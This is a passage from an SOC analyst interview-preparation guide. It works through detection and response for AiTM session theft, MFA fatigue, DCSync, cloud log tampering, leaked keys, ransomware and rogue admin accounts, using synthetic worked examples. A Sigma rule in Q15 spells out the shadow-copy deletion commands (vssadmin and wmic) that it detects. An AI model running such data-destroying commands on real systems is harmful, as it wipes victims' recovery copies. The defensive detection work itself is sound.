**Checklist:**
- [ ] I can map PtH to T1550.002, PtT to T1550.003 and Golden Ticket to T1558.001.
- [ ] I can describe the type 9 + `seclogo` source-side shape and its benign twin.
- [ ] I know the RC4 `0x17` overpass-the-hash shape on 4768.
- [ ] I can explain why KRBTGT is reset twice, and the 10-hour default wait.
- [ ] I baseline NTLM use per account before I alert.

---

### Q10. Impossible travel when MFA passed (source Q34)

**The question:**
"How do you investigate an impossible travel alert? Twist: the second sign-in passed MFA, and the original device is compliant and registered. Is it still a compromise?"

**Model answer:**
"Impossible travel means one account signs in from two places too far apart for the time between them. For example, Mumbai at 10:02 and Frankfurt at 10:20 is about 6,300 kilometres in 18 minutes. First I rule out benign causes: VPN or proxy exit points, cloud and mobile IP geolocation errors, and known travel.

Then I compare both sign-ins field by field: IP and its ASN, hosting or home ISP; device ID and compliance; user agent; MFA method and result; and session or token details. MFA passing does not clear it. Adversary-in-the-middle phishing steals the session cookie after the user completes MFA, so the attacker replays a token that already satisfies MFA. If the second sign-in comes from a hosting ASN with a new user agent, and it is followed by an inbox rule or mass downloads, I treat it as compromise. I revoke all sessions and refresh tokens, reset the password, review MFA methods for anything new, and review everything done after the suspicious sign-in."

**Explanation:**
- **The MFA detail to read:** many identity platforms show whether MFA was completed with a fresh prompt or satisfied by a claim already present in the token. A token claim on a sign-in from a new country and new device is a replay shape.
- **ATT&CK:** adversary-in-the-middle (T1557), stolen web session cookie (T1539), valid cloud accounts (T1078.004), and attacker-registered MFA device (T1098.005).
- **Post-login signals:** new inbox rules (T1564.008), forwarding rules (T1114.003), OAuth app consent, bulk file downloads, and new MFA methods.
- **Benign look-alikes:** a split-tunnel VPN that sends some traffic out in another country; a cloud proxy; a mobile carrier that geolocates to its central hub. These keep the same device ID and a consistent user agent, and they do not create inbox rules.
- **L1 vs L2:** L1 checks two cities. L2 checks the token, the device and the activity after the sign-in.

**Worked example:**
- **2026-12-16 09:58** — `p.kulkarni@corp.example` opens a link to `hxxps://sso-corp-example[.]test/login`.
- **10:02** — Sign-in from Mumbai, 198.51.100.23 (home ISP), device CORP-LT-118 (compliant), fresh MFA push approved.
- **10:20** — Sign-in from Frankfurt, 203.0.113.140 (hosting ASN), new browser user agent, no device ID, MFA satisfied by a token claim.
- **10:23** — Mailbox audit: new inbox rule moves messages containing "invoice" to RSS Feeds.
- **10:31** — The user confirms by phone, on the number in the HR directory, that they are in Mumbai.
- **Verdict:** adversary-in-the-middle session theft. True positive.
- **Action:** 10:34 revoke sessions and refresh tokens; 10:36 reset password; remove the inbox rule; block 203.0.113.140; find and purge the 09:58 phishing email from other mailboxes.

**Follow-up trap:**
"MFA succeeded, so it's safe?" — **Not necessarily.** Session cookies stolen after MFA, and MFA fatigue approvals, both produce a "successful MFA" record.

**Checklist:**
- [ ] I can list four benign causes of impossible travel.
- [ ] I compare IP, ASN, device ID, user agent, MFA detail and session for both sign-ins.
- [ ] I can explain AiTM token theft in two sentences.
- [ ] I know the post-login signals: inbox rules, forwarding, consent, downloads, new MFA methods.
- [ ] I revoke sessions and refresh tokens, not just the password.

---

### Q11. MFA fatigue when the user approved (source Q35)

**The question:**
"What is an MFA fatigue attack and how do you respond? Twist: the user approved the ninth push at 23:41 and reported it twenty minutes later, saying it was a mistake."

**Model answer:**
"MFA fatigue, or push bombing, is T1621, Multi-Factor Authentication Request Generation. The attacker already has the password and sends push after push until the user approves one, out of annoyance or confusion. The log pattern is many MFA challenges denied or timed out for one user in a short window, then an approval. A RECOMMENDED starting threshold is five or more pushes in ten minutes.

Because the user approved, I assume the attacker had a valid session for twenty minutes. I revoke all sessions and refresh tokens, reset the password, and review the MFA methods. Attackers often register their own authenticator straight after approval, so they don't need to bomb again. Then I review every action between 23:41 and containment: mail, file downloads, new rules, app consents. Finally, I find out how the password leaked, and I check whether the same source IP tried other accounts. Preventive fixes are number matching, phishing-resistant MFA such as FIDO2 passkeys, and rate limits on prompts."

**Explanation:**
- **Evidence:** identity sign-in logs with the MFA result per attempt (denied, timed out, approved), source IP and ASN; audit logs for security info registration (a new authenticator, a new phone number); file and mail audit logs after approval.
- **The IP is a pivot:** the same IP failing sign-ins on many accounts means a password spray (T1110.003) fed the bombing. Hunt by IP, not just by user.
- **Benign look-alikes:** a user whose phone keeps re-prompting because of a broken app; a misconfigured service that uses a human account. Both come from the user's own known IPs and devices.
- **L1 vs L2:** L1 resets the password. L2 removes the attacker's MFA method, reviews the session's actions, and pivots on the source IP.

**Worked example:**
- **2026-12-13 23:28–23:41** — `s.desai@corp.example`: 9 MFA pushes from 203.0.113.9 (hosting ASN); 8 denied or timed out.
- **23:41:20** — Push approved.
- **23:43** — Audit log: new authenticator app registered for `s.desai`.
- **23:47** — 312 files downloaded from the finance document site.
- **00:01** — User reports the approval to the service desk.
- **00:04** — Sessions and refresh tokens revoked. **00:06** — attacker's authenticator removed. **00:08** — password reset.
- **Pivot:** 203.0.113.9 also produced failed sign-ins on 14 other accounts in the same hour; one more account, with no MFA approval, needs a password reset.
- **Verdict:** T1621 after a password spray (T1110.003), with data access. Escalated to IR to review the 312 files for sensitive data.

**Follow-up trap:**
"The user denied every prompt. Is it resolved?" — **No.** The attacker still has a valid password. Reset it and find out how it leaked.

**Checklist:**
- [ ] I can map MFA fatigue to T1621 and state the RECOMMENDED threshold (≥5 pushes in 10 minutes).
- [ ] I check for attacker-registered MFA methods after any approval.
- [ ] I review all session activity between approval and containment.
- [ ] I pivot on the source IP for other targeted accounts.
- [ ] I can name three preventive controls.

---

### Q12. DCSync, and the sync account that may or may not be legitimate (source Q36)

**The question:**
"What is DCSync and how do you detect it? Twist: your 4662 rule fires for the directory-sync service account. That account is allowed to replicate. Legitimate or not?"

**Model answer:**
"DCSync, T1003.006, abuses Active Directory replication rights. The attacker pretends to be a domain controller and asks a real DC for password hashes, including KRBTGT. I detect it with Event 4662 on domain controllers, where the properties include the replication GUIDs `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`, DS-Replication-Get-Changes, and `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`, DS-Replication-Get-Changes-All, and the requesting account is not a DC computer account. This needs Directory Service Access auditing on the DCs.

For the sync account, being allowed is not the same as being normal. 4662 has no source IP, so I take its Logon ID and match it to the 4624 on the same DC to get the IP. If the request comes from the known sync server at its usual cadence, it is expected. If it comes from any other host, the account's credentials are being used by someone else. That is a full domain compromise and a critical incident."

**Explanation:**
- **The Logon ID join:** `SubjectLogonId` in 4662 equals `TargetLogonId` in the matching 4624 on the same DC. That gives the source IP and workstation name. This is the single most important L2 move for this alert.
- **Network evidence:** sensors that parse DRSUAPI can flag replication requests (GetNCChanges) coming from non-DC IPs.
- **Benign filtering:** DCs replicate constantly using their own computer accounts. Filter on your **list of real DC accounts**, not on "any account ending in `$`", because an attacker can use a compromised computer account.
- **Audit the rights:** list every principal holding Replicating Directory Changes All. Anyone who is not a DC and not a documented sync account is a finding, even if no alert has fired.
- **If confirmed:** reset KRBTGT twice (with the wait from Q9), reset the sync account and all privileged accounts, and hunt for Golden Ticket use.
- **L1 vs L2:** L1 knows the Event ID. L2 knows the GUIDs, the audit prerequisite, the Logon ID join, and the recovery plan.

**Worked example:**
- **2026-12-13 03:22:41** — DC-01 (10.10.1.10): 4662, subject `CORP\svc_dirsync`, properties include `{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}` and `{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}`, Logon ID `0x3E7A21C`.
- **03:22:40** — Matching 4624 type 3 on DC-01, Logon ID `0x3E7A21C`, source 10.40.8.66 (WS-DEV-066).
- **Baseline:** `svc_dirsync` replicates only from SYNC-01 (10.10.2.15), every 30 minutes.
- **Verdict:** DCSync with stolen sync-account credentials. Critical; assume all domain hashes are exposed.
- **Action:** isolate WS-DEV-066; reset `svc_dirsync` and update the sync server; begin the KRBTGT double reset; reset privileged accounts; declare a major incident.

**Follow-up trap:**
"Which accounts legitimately have replication rights?" — **Domain controllers, and sometimes documented identity-sync service accounts.** Any other holder is a finding.

**Checklist:**
- [ ] I can say both DCSync GUIDs and what each one means.
- [ ] I know 4662 needs Directory Service Access auditing.
- [ ] I can join 4662 to 4624 by Logon ID to get the source IP.
- [ ] I filter on the real DC list, not on a trailing `$`.
- [ ] I can outline recovery: KRBTGT double reset and privileged resets.

---

### Q13. Shared responsibility, cloud audit events, and a stopped trail (source Q37)

**The question:**
"Explain the cloud shared responsibility model and the key audit events you monitor. Twist: AWS CloudTrail shows `StopLogging` on your main trail at 02:10 UTC. What do you do, and where do you look for what happened during the gap?"

**Model answer:**
"The provider secures the infrastructure, security of the cloud. The customer secures configurations, identities, data and workloads, security in the cloud. The split moves with the service model: in IaaS we own much more than in SaaS. Most cloud breaches come from customer-side misconfiguration and stolen credentials.

In CloudTrail I watch `ConsoleLogin`, especially root or without MFA; `CreateUser`, `CreateAccessKey`, `AttachUserPolicy` and `PutUserPolicy` for privilege escalation; `StopLogging` and `DeleteTrail` for defence evasion; `PutBucketPolicy` and `PutBucketAcl` for exposure; and `AuthorizeSecurityGroupIngress` opening 0.0.0.0/0 to ports 22 or 3389.

For the twist: `StopLogging` is T1562.008, disabling cloud logs, and the call itself is recorded. I restart logging, then identify the caller from `userIdentity`, `sourceIPAddress` and `userAgent`, and disable that principal. For the gap, CloudTrail Event history keeps 90 days of management events even when a trail is stopped. I also check VPC Flow Logs and billing."

**Explanation:**
- **Fields that matter:** `eventName`, `eventSource`, `userIdentity.type` (Root, IAMUser, AssumedRole), `userIdentity.arn`, `accessKeyId`, `sourceIPAddress`, `userAgent`, `awsRegion`, `errorCode`. A burst of `AccessDenied` errors is an enumeration shape.
- **Management vs data events:** `ListBuckets` is a management event. `GetObject` is a data event and is logged only if S3 data events are enabled. If they are not, say so: "I cannot prove what was read."
- **Other clouds:** Azure has the Activity Log plus Entra ID sign-in and audit logs; Google Cloud has Cloud Audit Logs. The questions are the same: who, from where, which API, which result.
- **Benign look-alikes:** infrastructure-as-code pipelines legitimately update trails; they use a known role, from known CI IPs, inside a change window.
- **L1 vs L2:** L1 lists event names. L2 knows the gap-filling sources and the data-event blind spot.

**Worked example (UTC):**
- **2026-12-14 02:10:33** — `StopLogging` on trail `org-trail`, by IAM user `deploy-bot`, access key `AKIA…EXMP` (synthetic), from 203.0.113.88, user agent `aws-cli`. `deploy-bot` normally acts only through a CI role from 198.51.100.200.
- **Event history:** 02:11 `CreateUser support-temp`; 02:12 `AttachUserPolicy` (AdministratorAccess) to `support-temp`; 02:14 `CreateAccessKey` for `support-temp`; 02:20 `RunInstances` × 8 in a region the company never uses.
- **02:31** — `StartLogging`; `deploy-bot` keys deactivated; `support-temp` keys deactivated; instances snapshotted, then stopped.
- **Verdict:** stolen long-term key, defence evasion, privilege escalation and resource hijacking (T1496).

**Follow-up trap:**
"Root signed in with MFA from a known IP. Any concern?" — **Yes.** Root should almost never be used day to day. Ask who used it and why, and confirm it matches an approved break-glass procedure.

**Checklist:**
- [ ] I can explain shared responsibility across IaaS, PaaS and SaaS.
- [ ] I can list eight CloudTrail events and why each matters.
- [ ] I can map `StopLogging` to T1562.008.
- [ ] I know Event history keeps 90 days of management events.
- [ ] I know `GetObject` needs data events enabled.

---

### Q14. A cloud key in a public repository, six days late (source Q38)

**The question:**
"A cloud access key was found in a public code repository. What do you do? Twist: it was public for six days before anyone noticed."

**Model answer:**
"I treat it as compromised immediately. Automated scanners often harvest exposed keys within minutes, so six days means I must assume use. First, I deactivate the key. Deleting the repository or the commit does not help, because history, forks and caches keep it. Second, I review every API call made with that `accessKeyId` since the commit time, in all regions: `GetCallerIdentity` as the attacker's first check, `List` and `Describe` enumeration, `RunInstances` for crypto-mining, `ListBuckets` and `GetObject` for data access, and persistence like `CreateUser`, `CreateAccessKey`, `CreateLoginProfile`, `CreateRole` and new functions.

Third, every principal created with that key is now in scope. I review them the same way, recursively. Fourth, billing and resources in every region, because attackers like regions nobody watches. Finally, the fix: rotate, remove the secret from history, turn on secret scanning, and move to short-lived credentials through roles."

**Explanation:**
- **Deactivate before delete:** deactivation is reversible and keeps the key ID clear in the logs while you investigate. Delete after the investigation.
- **Recursive scoping:** key → users and keys it created → what those did. Attackers create backup access early, often within the first hour.
- **Data access blind spot:** without S3 data events, there is no `GetObject` record. Use S3 server access logs if enabled, or state the gap plainly in the report.
- **ATT&CK:** credentials in files (T1552.001), valid cloud accounts (T1078.004), resource hijacking (T1496), account creation (T1136.003).
- **L1 vs L2:** L1 rotates the key. L2 builds the full activity timeline of the key and everything it created.

**Worked example (UTC):**
- **2026-12-08 16:40** — Key `AKIA…K7QP` (synthetic) committed to a public repository.
- **16:47** — `GetCallerIdentity` from 198.51.100.150: seven minutes after the commit.
- **16:49** — `ListBuckets`, then 40 `AccessDenied` errors on IAM calls.
- **2026-12-09 03:12** — `CreateUser backup-sync`, then `CreateAccessKey` for it.
- **2026-12-10** — `backup-sync` runs `RunInstances`: 24 GPU instances in an unused region.
- **2026-12-14 09:05** — Discovery. **09:09** — both keys deactivated; instances stopped after snapshots; `backup-sync` disabled.
- **Verdict:** compromised key with persistence and resource hijacking; data access not provable because S3 data events were off. Logged as a gap.

**Follow-up trap:**
"You deleted the key. Are you done?" — **No.** Check for persistence the attacker created with it: new users, keys, roles, login profiles and functions.

**Checklist:**
- [ ] I deactivate first, and I explain why deleting the repo is not containment.
- [ ] I search all regions from the commit time onward.
- [ ] I scope recursively through every principal the key created.
- [ ] I state the data-event blind spot honestly.
- [ ] I can name the long-term fixes: secret scanning and short-lived credentials.

---

### Q15. Detection engineering and a Sigma rule, out loud (source Q39)

**The question:**
"What is detection engineering, and what is a Sigma rule? Twist: write the logic for shadow copy deletion out loud, and tell me how you test it before production."

**Model answer:**
"Detection engineering means building detections like software: version control, peer review, testing and metrics. The lifecycle is threat requirement, data source check, logic, testing, deployment, monitoring and tuning, and finally retirement. Sigma is an open, vendor-neutral YAML format for log rules that converts into many SIEM query languages. A rule has a `logsource`, a `detection` block with selections and a condition, a `level`, and ATT&CK `tags`.

For shadow copy deletion, T1490: log source is Windows process creation. Selection one: the image ends with `vssadmin.exe`, or its original file name is `VSSADMIN.EXE`, and the command line contains both 'delete' and 'shadows'. Selection two: the same for `wmic.exe` with 'shadowcopy' and 'delete'. Condition: either one. Level high.

To test it, I run a safe simulation in an authorized lab and confirm each variant fires. Then I backtest against 30 days of history, a RECOMMENDED window, to estimate false positives. Finally peer review, merge, deploy, and watch the alert volume for the first two weeks."

**Explanation:**
- **Why `OriginalFileName`:** Sysmon 1 records the file's embedded original name. If an attacker renames `vssadmin.exe`, the image path changes but the original name does not.
- **Variants to remember:** `vssadmin resize shadowstorage` (shrinking storage to wipe copies), WMI-based deletion through PowerShell, and backup-catalogue deletion. One rule rarely covers all procedures; document what it does not cover.
- **The rule (illustrative; tune before use):**

```yaml
title: Shadow Copy Deletion via Vssadmin or WMIC
status: experimental
description: Detects deletion of Volume Shadow Copies before encryption
logsource:
  product: windows
  category: process_creation
detection:
  sel_vss_img:
    - Image|endswith: '\vssadmin.exe'
    - OriginalFileName: 'VSSADMIN.EXE'
  sel_vss_cmd:
    CommandLine|contains|all:
      - 'delete'
      - 'shadows'
  sel_wmic_img:
    - Image|endswith: '\wmic.exe'
    - OriginalFileName: 'wmic.exe'
  sel_wmic_cmd:
    CommandLine|contains|all:
      - 'shadowcopy'
      - 'delete'
  condition: (sel_vss_img and sel_vss_cmd) or (sel_wmic_img and sel_wmic_cmd)
falsepositives:
  - Backup software maintenance; verify signer and change ticket
level: high
tags:
  - attack.impact
  - attack.t1490
```

- **Metrics:** true-positive rate in tests, false positives per week, mean time to triage, and the date the rule was last tested.
- **L1 vs L2:** L1 knows Sigma exists. L2 can say the rule out loud, explain the evasion it resists, and describe its test plan.

**Worked example:**
- **2026-12-15 10:00** — Lab replay on LAB-WIN-01 (10.20.30.41), authorized change CHG-LAB-0911: three variants run; 2 of 3 detected. The PowerShell-WMI variant is missed and documented as out of scope; a second rule is ticketed.
- **10:40** — 30-day backtest: 2 hits, both `wmic.exe` run by the signed ExampleBackup agent on BKP-01 under change tickets. Added as a narrow, documented exclusion (path + signer + host).
- **11:15** — Peer review approved; deployed at level high, tagged T1490.

**Follow-up trap:**
"How do you test a rule before production?" — **Replay known-bad behaviour in an authorized lab, and backtest against about 30 days of history (RECOMMENDED) to estimate false-positive volume.**

**Checklist:**
- [ ] I can list the detection lifecycle stages in order.
- [ ] I can name the four parts of a Sigma rule.
- [ ] I can say a shadow-deletion rule out loud, including `OriginalFileName`.
- [ ] I can describe a lab replay plus a 30-day backtest.
- [ ] I document which procedures a rule does not cover.

---

### Q16. Tuning a noisy rule when leadership wants it gone (source Q40)

**The question:**
"How do you tune a noisy rule without creating blind spots? Twist: the 'Encoded PowerShell' rule fires about 400 times a week, and leadership wants it disabled."

**Model answer:**
"Disabling it turns 400 alerts into zero coverage, so I offer a tuned version instead. First, I analyse the false positives. What verifiable attributes do they share: a signed binary at a fixed path, a service account, a host group? Second, I write narrow exclusions that combine several conditions. For example, exclude `C:\Program Files\ExampleBackup\agent.exe`, signed by the expected publisher, running as `svc_backup`, on backup hosts. Never all of `svc_backup`, and never anything containing 'backup'.

Third, I consider adding context instead of excluding: lower the severity, require a second signal such as a network connection to a rare domain, or feed it into a risk score. Fourth, every exclusion gets an owner, a reason and a review date. Quarterly is a RECOMMENDED cadence. Then I measure before and after, and I replay my test cases to prove the tuned rule still catches the bad version. I give leadership those numbers."

**Explanation:**
- **Why combined conditions:** each condition alone is easy to fake. A path, a valid signature from a specific publisher, an account and a host group together are much harder.
- **Never by name only:** attackers rename binaries to match excluded names. Use path + hash or path + signer.
- **Risk-based alerting:** many weak signals become one strong alert when they add up on the same host or user. This keeps visibility without flooding the queue.
- **Measure both sides:** alert volume per week, and detection of the test cases. Tuning that loses the test cases is not tuning; it is removal.
- **L1 vs L2:** L1 asks for the rule to be quiet. L2 makes it quiet and proves it still works.

**Worked example:**
- **Week of 2026-12-07** — the rule fires 412 times. 380 come from `C:\Program Files\ExampleBackup\agent.exe` (signed by ExampleBackup Ltd) as `svc_backup` on BKP-01 to BKP-04. 20 come from the configuration-management client during the Tuesday maintenance window. 12 are mixed.
- **Tuning:** exclusion 1 = path + signer + `svc_backup` + BKP host group. Exclusion 2 = signed management client as parent + the maintenance-window time.
- **Week of 2026-12-14** — 27 alerts. A lab replay of 5 malicious encoded commands: 5 of 5 still detected.
- **Record:** both exclusions logged with owner, reason and review date 2027-03-15.
- **Verdict:** a 93% volume cut with no test loss. Leadership accepts the tuned rule.

**Follow-up trap:**
"Why not exclude by process name only?" — **Because attackers rename malware to match excluded names.** Use path, hash or signer combinations.

**Checklist:**
- [ ] I start tuning with false-positive analysis, not with an exclusion.
- [ ] My exclusions combine at least three conditions.
- [ ] I know alternatives to exclusion: severity, a second signal, risk scoring.
- [ ] Every exclusion has an owner, a reason and a review date.
- [ ] I measure volume and test detection, before and after.

---

## Section C: Incident Response and Scenarios (Q17–Q24)

---

### Q17. The incident response lifecycle, old and new (source Q41)

**The question:**
"Describe the incident response lifecycle. Twist: NIST revised SP 800-61 in 2025. What changed, and does it change what you actually do on shift?"

**Model answer:**
"NIST SP 800-61 Revision 2 describes four phases. Preparation: plans, playbooks, tools and training. Detection and Analysis: identify, validate, scope and prioritise. Containment, Eradication and Recovery: stop the spread, remove the threat, restore safely. And Post-Incident Activity: lessons learned and better detections. SANS uses six steps: Preparation, Identification, Containment, Eradication, Recovery and Lessons Learned.

Revision 3, published in 2025, reorganises the recommendations around the NIST Cybersecurity Framework 2.0 functions: Govern, Identify, Protect, Detect, Respond and Recover. The message is that incident response is part of overall risk management, not a separate silo. Preparation and lessons learned now sit across Govern, Identify and Protect.

On shift, my operational flow barely changes. I still detect, analyse, contain, eradicate and recover, and I still loop back. If I find a new persistence mechanism during eradication, I go back to analysis and re-scope. What changes is how we report and improve: findings feed governance and risk decisions, not just a closed ticket."

**Explanation:**
- **Iteration is the point:** new evidence during eradication sends you back to analysis. A linear answer is an L1 answer.
- **L2 ownership by phase:** Detection and Analysis (timeline, scope, severity), Containment (recommend and execute within authority), Eradication (verify removal, not just remove), Post-Incident (write the detection improvement and the lessons-learned input).
- **Preparation is testable:** playbooks that were never exercised fail at 2 AM. Tabletop exercises and logging checks are part of preparation.
- **L1 vs L2:** L1 lists phases. L2 knows Rev. 2 vs Rev. 3, and explains the loop with a real example.

**Worked example — one incident through the phases:**
- **Detection and Analysis, 09:05** — Phishing payload on WS-HR-011 (10.40.4.11) found via a 4104 alert; scope: one host, one user.
- **Containment, 09:20** — Host isolated, user sessions revoked.
- **Eradication, 10:10** — Run key removed. A sweep finds a WMI subscription (Sysmon 19, 20, 21) created at 09:07.
- **Back to analysis, 10:15** — The WMI consumer points to a share on FS-03, so scope widens to every host that read that share.
- **Recovery, 15:30** — Two hosts re-imaged; monitoring increased for 14 days.
- **Post-incident, 2026-12-18** — New Sysmon 19-21 rule written and tested; the lessons-learned note sent to the email security owner.

**Follow-up trap:**
"Which phase do teams skip most often?" — **Lessons learned,** which is why the same incidents repeat.

**Checklist:**
- [ ] I can say the four Rev. 2 phases and the six SANS steps.
- [ ] I can name the six CSF 2.0 functions used in Rev. 3.
- [ ] I can explain the loop with an example of re-scoping.
- [ ] I can say what L2 owns in each phase.
- [ ] I never call the process linear.

---

### Q18. Containment against business pressure, and the order of volatility (source Q42)

**The question:**
"How do you decide on containment, and what is the order of volatility? Twist: the compromised host is the production billing database, and the business refuses to isolate it."

**Model answer:**
"Containment balances three things: stopping damage, preserving evidence and keeping the business running. My options range from full network isolation through EDR, which keeps memory intact for remote forensics, to disabling accounts, blocking indicators, and segmenting traffic. I avoid powering a host off unless I am told to, because memory evidence is lost: running processes, network connections, injected code and sometimes encryption keys.

The order of volatility, from RFC 3227, says collect the most volatile first: registers and cache; then memory, routing and ARP tables, and process lists; then temporary files; then disk; then remote logs; and finally archive media.

For the billing database, I offer partial containment. Block all outbound internet traffic from the server; allow inbound only from the application tier; kill the malicious process; disable the compromised account; capture memory first. The business owner signs a written risk acceptance in the ticket, and we agree tripwires: if we see encryption or outbound data transfer, we isolate fully, no discussion."

**Explanation:**
- **Containment menu, mildest to strongest:** block indicators → disable accounts → kill processes → restrict egress → micro-segmentation → full isolation → power off (last resort).
- **Decision factors:** is damage active (encryption, exfiltration)? Is the attacker interactive? What is the evidence value? What does downtime cost per hour?
- **Exception:** during active ransomware encryption, immediate isolation beats evidence collection.
- **Risk acceptance:** the SOC recommends; the business owner accepts the risk in writing. That protects the analyst and makes the decision traceable.
- **L1 vs L2:** L1 says "isolate". L2 offers graded options, gets risk acceptance, and sets tripwires.

**Worked example:**
- **13:52** — DB-BILL-01 (10.70.2.30) beacons to 203.0.113.200 every 300 seconds from `C:\ProgramData\dbhelp\svc.exe`.
- **14:05** — Risk call. The business refuses isolation during the month-end billing run.
- **14:08** — The business owner records risk acceptance in ticket INC-LAB-2207.
- **14:10** — Firewall: deny all egress from 10.70.2.30; allow inbound only from 10.70.3.0/24 (app tier).
- **14:12** — Memory captured to the evidence share; SHA-256 recorded.
- **14:20** — Malicious process killed; service account `svc_dbjob` disabled.
- **Tripwires:** any outbound attempt, or file-rename spikes on the data volume, trigger full isolation.
- **Verdict:** contained with partial isolation; evidence preserved. Full re-build scheduled after the billing run.

**Follow-up trap:**
"Should you tell the user their machine is compromised before isolating it?" — **Follow the playbook.** If insider activity is suspected, tipping off the user can destroy evidence.

**Checklist:**
- [ ] I can list containment options from mildest to strongest.
- [ ] I can recite the RFC 3227 order of volatility.
- [ ] I know when isolation beats evidence collection.
- [ ] I get written risk acceptance when the business declines containment.
- [ ] I set tripwires that trigger full isolation automatically.

---

### Q19. Phishing credentials entered 20 minutes ago, and MFA did not help (source Q43)

**The question:**
"A user clicked a phishing link and entered their credentials 20 minutes ago. What do you do? Twist: the sign-in logs show the attacker's session at 14:11 passed MFA."

**Model answer:**
"Identity containment comes first, because the attacker may already be inside. One: reset the password, revoke all active sessions and refresh tokens, and check MFA methods for anything new. Two: review sign-ins since the click: new IPs, devices, countries, and what each session accessed. Three: check mailbox and SaaS persistence: new inbox rules, forwarding, OAuth app consents, and sent items, because compromised accounts are used to phish colleagues. Four: check the endpoint: did the page also deliver a download? Five: scope and block: find the other recipients and clickers, purge the email, and block the domain.

For the twist: MFA passing at 14:11 tells me this was probably an adversary-in-the-middle page. It relayed the login to the real service and stole the session cookie after MFA. So a password reset alone does nothing. The stolen session keeps working until I revoke it. Session and token revocation is the containment step here, and I verify afterwards that the attacker's IP has no successful activity."

**Explanation:**
- **Verify the revocation:** check that sign-ins and API calls from the attacker IP fail after revocation. Some apps hold their own sessions; include them.
- **Evidence:** proxy logs for the click and the credential POST; identity sign-in logs; mailbox audit logs (rule creation, `Send` events); OAuth consent audit events.
- **ATT&CK:** T1566.002 (spearphishing link), T1557 (AiTM), T1539 (session cookie), T1564.008 (inbox hiding rules), T1534 (internal spearphishing).
- **L1 vs L2:** L1 resets the password. L2 revokes sessions, explains why, hunts persistence, and scopes the campaign.

**Worked example:**
- **14:02** — `a.sharma@corp.example` clicks `hxxps://sso-example[.]test/auth` (proxy log).
- **14:04** — Proxy: HTTP POST to the same host. Credentials submitted.
- **14:11** — Sign-in from 198.51.100.44 (hosting ASN, first seen), MFA satisfied, new user agent.
- **14:13** — Inbox rule "RSS" moves all mail from `finance@corp.example` to RSS Feeds.
- **14:24** — Alert reaches L2. **14:26** — sessions and tokens revoked. **14:28** — password reset; inbox rule removed. **14:31** — no new MFA method found.
- **14:40** — 37 other recipients identified; 2 more clicked; both contained by 15:05. Email purged; domain blocked.
- **Verdict:** AiTM credential and session theft; contained in 15 minutes from the alert.

**Follow-up trap:**
"You reset the password. Is the attacker out?" — **Not necessarily.** Existing sessions, refresh tokens and OAuth grants stay valid until they are revoked.

**Checklist:**
- [ ] I contain identity before I investigate.
- [ ] I can explain why AiTM beats MFA in two sentences.
- [ ] I check inbox rules, forwarding, OAuth consents and sent items.
- [ ] I verify that revocation actually worked.
- [ ] I scope other recipients and clickers.

---

### Q20. 2 AM ransomware, and the encryption is coming from somewhere else (source Q44)

**The question:**
"At 2 AM, EDR shows a file server renaming hundreds of files to `.locked`. What do you do? Twist: the process doing the renaming is not on the file server. The files are being changed over SMB from a workstation."

**Model answer:**
"This is active ransomware, a critical incident. One: isolate the file server through EDR immediately, and page the shift lead and IR on-call according to the escalation matrix. I don't wait for business hours. Two: find the source. On a file server, writes that come in over SMB often appear as the System process, not as a named program. So I use the SMB session data, share-access auditing like 5140 and 5145, and EDR network events to get the source IP and account. Then I isolate that workstation too, because it is the real encryptor. Three: disable the account doing the writes, and check where else it has logged on recently. Four: protect backups: confirm they are offline or immutable and not reachable from the compromised domain. Five: preserve evidence: the ransom note, a sample encrypted file, and memory from the source workstation if possible. I start the timeline at the first rename. Legal and management handle notifications, such as CERT-In within six hours of noticing."

**Explanation:**
- **The System process clue:** remote file operations on a Windows file server are handled by the kernel's SMB server, so the local process looks like `System` (PID 4). An L1 analyst may hunt for a malicious process on the server and find none.
- **Share auditing:** 5140 (a network share was accessed) and 5145 (detailed file share check) give the source address and account. 5145 is very noisy; it is usually enabled only on sensitive servers.
- **Both ends:** isolating only the server stops the damage there, but the workstation can still encrypt other shares.
- **L1 vs L2:** L1 isolates the server. L2 finds the encryptor, isolates both, and protects backups.

**Worked example:**
- **02:03** — EDR on FS-01 (10.70.1.11): 600 renames to `.locked` in 2 minutes; process `System` (PID 4). The incident is noticed.
- **02:05** — FS-01 isolated via EDR.
- **02:06** — 5145 events: account `CORP\m.joshi`, source 10.40.6.58 (WS-MKT-058).
- **02:08** — WS-MKT-058 isolated. **02:10** — `m.joshi` disabled. **02:12** — IR on-call and shift lead paged.
- **02:20** — Backup admin confirms immutable snapshots; the backup network is not domain-joined.
- **02:30** — Hunt: `m.joshi` 4624 type 3 on 6 other servers since 01:40; all 6 isolated by 02:50. Ransom note `README_RESTORE.txt` preserved with its hash.
- **Clock:** noticed 02:03 IST → CERT-In report due by 08:03 IST, owned by the designated reporting officer.

**Follow-up trap:**
"Should the SOC analyst decide whether to pay the ransom?" — **No.** That is a business, legal and executive decision. The SOC provides facts.

**Checklist:**
- [ ] I isolate first and page IR without waiting for business hours.
- [ ] I know remote SMB writes often show as `System` (PID 4) on the server.
- [ ] I can name 5140 and 5145 and how they find the source.
- [ ] I isolate both the target and the source.
- [ ] I record the "noticed" time for the CERT-In clock.

---

### Q21. `svc_backup2` in Domain Admins at 01:47, and "not me" (source Q45)

**The question:**
"A new account `svc_backup2` was created at 01:47 and added to Domain Admins. Nobody raised a change ticket. What do you do? Twist: the admin whose account created it says, 'That wasn't me.'"

**Model answer:**
"I gather the evidence chain first. 4720 for the account creation. 4728 for the add to Domain Admins, which is a global group. Both events show the subject account and its Logon ID. I join that Logon ID to the 4624 on the same DC to get the logon type and source IP. Then I check the subject account for signs of compromise: unusual hours, an unusual source host, recent credential-theft alerts.

I verify with the identity team through a trusted channel, because emergency changes do happen. But unless it is confirmed legitimate quickly, I escalate as high or critical: disable `svc_backup2`, remove it from privileged groups, and check what it already did, its logons, Kerberos ticket requests in 4768 and 4769, and any directory or Group Policy changes.

For the twist: if the real admin says 'not me', I treat that admin's account as compromised. I reset it, revoke its sessions, and investigate the source host it was used from."

**Explanation:**
- **Join pattern:** 4720/4728 subject Logon ID → 4624 `TargetLogonId` on the same DC → `IpAddress` and `WorkstationName`. Same trick as DCSync in Q12.
- **What else to check in the window:** 4672 (special privileges assigned at logon); 5136 (directory object modified, including Group Policy objects) if Directory Service Changes auditing is on; 4738 (user account changed); other 4720s.
- **Persistence twin:** attackers often create two accounts, one obvious and one quiet. Search all 4720 and group-change events in the same hour.
